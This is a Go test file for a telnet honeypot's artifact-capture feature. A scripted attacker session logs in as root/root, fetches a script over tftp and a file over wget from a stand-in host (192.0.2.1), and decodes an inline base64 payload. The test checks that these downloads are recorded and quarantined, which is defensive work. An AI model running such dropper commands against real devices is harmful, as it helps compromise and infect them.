package TELNET

import (
	"path/filepath"
	"regexp"
	"sync"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/artifacts"
	"github.com/harperaa/gideon/v3/internal/parser"
	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

type lockedTracer struct {
	mu     sync.Mutex
	events []tracer.Event
}

func (l *lockedTracer) TraceEvent(event tracer.Event) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.events = append(l.events, event)
}

func TestHandleTelnetConnection_Artifacts(t *testing.T) {
	tr := &lockedTracer{}
	dir := filepath.Join(t.TempDir(), "quarantine")
	capture, err := artifacts.New(artifacts.Config{
		Directory: dir, MinBodyBytes: 8, MaxArtifactBytes: 1000, MaxTotalBytes: 1 << 20,
		RateLimitRequests: 100, RateLimitWindowSeconds: 60, QueueSize: 16,
	}, tr)
	require.NoError(t, err)
	strategy := newTelnetStrategy()
	strategy.SetArtifactCapture(capture)

	servConf := parser.GideonServiceConfiguration{
		PasswordRegex: ".*",
		ServerName:    "srv",
		Commands:      []parser.Command{{Regex: regexp.MustCompile("^/bin/busybox"), Handler: "ok", Name: "busybox"}},
	}
	conn := newScriptedConn("root\nroot\n" +
		"/bin/busybox tftp -g -r a.sh 192.0.2.1\n" +
		"wget http://192.0.2.1/b\n" +
		"echo c3ludGhldGlj | base64 -d > x\n" +
		"exit\n")
	handleTelnetConnection(conn, servConf, tr, strategy)
	capture.Close(10 * time.Second)

	urls := map[string][]string{}
	var captured []tracer.Event
	var sessionID string
	for _, event := range tr.events {
		if event.Artifact != nil {
			captured = append(captured, event)
			continue
		}
		if event.Status == tracer.Interaction.String() {
			urls[event.Command] = event.ArtifactURLs
			sessionID = event.ID
		}
	}
	assert.Equal(t, map[string][]string{
		"/bin/busybox tftp -g -r a.sh 192.0.2.1": {"tftp://192.0.2.1/a.sh"},
		"wget http://192.0.2.1/b":                {"http://192.0.2.1/b"},
		"echo c3ludGhldGlj | base64 -d > x":      nil,
	}, urls)
	require.Len(t, captured, 1)
	assert.Equal(t, artifacts.SourceInlinePayload, captured[0].Artifact.Source)
	assert.Equal(t, "TELNET", captured[0].Protocol)
	assert.Equal(t, sessionID, captured[0].ID)
	assert.FileExists(t, filepath.Join(dir, captured[0].Artifact.SHA256))
}
